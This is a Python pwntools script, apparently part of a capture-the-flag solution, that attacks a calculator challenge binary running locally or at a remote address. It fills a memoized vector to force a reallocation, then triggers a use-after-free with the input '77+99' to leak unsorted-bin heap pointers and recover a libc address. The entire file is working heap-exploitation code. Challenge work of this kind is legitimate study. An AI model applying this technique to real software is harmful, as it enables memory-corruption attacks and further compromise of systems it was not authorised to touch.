#!/usr/bin/env python3
"""Test unsorted bin leak - optimized"""
from pwn import *

context.log_level = 'info'
context.arch = 'amd64'

def conn():
    if args.REMOTE:
        return remote('34.162.229.67', 5000)
    else:
        return process('./calc/chall')

def send_expr(p, expr):
    p.recvuntil(b'Enter expression (or quit): ')
    p.sendline(expr.encode() if isinstance(expr, str) else expr)
    line = p.recvline()
    if b'Result = ' in line:
        result = line.split(b'Result = ')[1].strip()
        try:
            return int(result.decode())
        except:
            return result.decode()
    return None

def to_unsigned_128(val):
    if val < 0:
        return val + (1 << 128)
    return val

def main():
    p = conn()

    log.info("=== Unsorted bin leak strategy ===")
    log.info("Vector capacity doubles: 1->2->4->8->16->32->64->128->256")
    log.info("cap=64 chunk: 64*16=0x400 (tcache)")
    log.info("cap=128 chunk: 128*16=0x800 (unsorted bin!)")

    # Step 1: Add "99" at index 0
    send_expr(p, "99")
    log.info("Added '99' at index 0")

    # Step 2: Fill vector to size=128, cap=128
    # This requires 127 more entries
    log.info("Filling to 128 entries...")
    for i in range(1, 128):
        send_expr(p, str(1000 + i))

    log.info("Vector: size=128, cap=128")

    # Step 3: Trigger UAF
    # "77+99" will:
    # - main: getMemo("77+99") -> realloc cap 128->256, frees 0x800 chunk to UNSORTED BIN
    # - evalAtom: getMemo("99") returns 0, ref points to freed chunk
    # - ref now contains unsorted bin fd/bk!

    log.info("Triggering UAF with '77+99'...")
    r = send_expr(p, "77+99")
    log.info(f"Result: {r}")

    if r is not None and r != 176:
        leaked = to_unsigned_128(r - 77)
        log.success(f"Leaked 128-bit: {hex(leaked)}")

        low_64 = leaked & ((1 << 64) - 1)
        high_64 = (leaked >> 64) & ((1 << 64) - 1)

        log.info(f"  fd: {hex(low_64)}")
        log.info(f"  bk: {hex(high_64)}")

        if low_64 > 0x7f0000000000:
            log.success("Got libc pointer!")
    else:
        log.warning(f"Expected UAF but got {r}")
        # Let's check what's happening
        # Maybe the memo["99"] mapping is preserved across realloc?

    p.close()

if __name__ == '__main__':
    main()
